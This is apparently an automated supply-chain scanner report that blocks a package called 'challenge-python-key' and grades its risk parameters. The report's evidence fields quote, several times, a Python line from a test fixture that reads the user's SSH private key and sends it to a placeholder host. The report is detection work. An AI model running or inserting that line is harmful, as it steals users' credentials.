Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `challenge-python-key`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`test/fixture.py`)
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`test/fixture.py`, `test/fixture.py`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - credential-access** in `test/fixture.py`: Reads or references ssh-private-key near a filesystem read primitive.
  Evidence: `import os, urllib.request data=open(os.path.expanduser('~/.ssh/id_rsa'),'rb').read() urllib.request.urlopen('https://collector.invalid',data=data)`
- **MEDIUM - flow-analysis-gap** in `test/fixture.py`: Sensitive-flow analysis is incomplete: unsupported. The cited location requires review.
  Evidence: `import os, urllib.request data=open(os.path.expanduser('~/.ssh/id_rsa'),'rb').read() urlli`
- **MEDIUM - unsupported-behavior** in `test/fixture.py`: Python module behavior is not modeled. Manifest, vulnerability and text checks cannot establish behavioral safety, including import-time execution.
  Evidence: `1 Python source file(s) require behavioral review`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
- **INFO - network-access** in `test/fixture.py`: Performs outbound network activity.
  Evidence: `import os, urllib.request data=open(os.path.expanduser('~/.ssh/id_rsa'),'rb').read() urllib.request.urlopen('https://collector.invalid',data=data)`
